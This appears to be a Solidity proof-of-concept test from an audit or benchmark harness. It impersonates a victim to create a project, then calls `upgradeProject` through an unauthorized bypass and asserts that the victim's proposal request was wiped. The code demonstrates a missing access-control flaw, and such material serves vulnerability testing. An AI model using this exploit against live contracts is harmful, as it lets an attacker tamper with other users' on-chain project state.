// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_426_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234567890));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "proposal request not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("upgradeProjectNoAuth", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "requestProposalID not reset");
    }
}
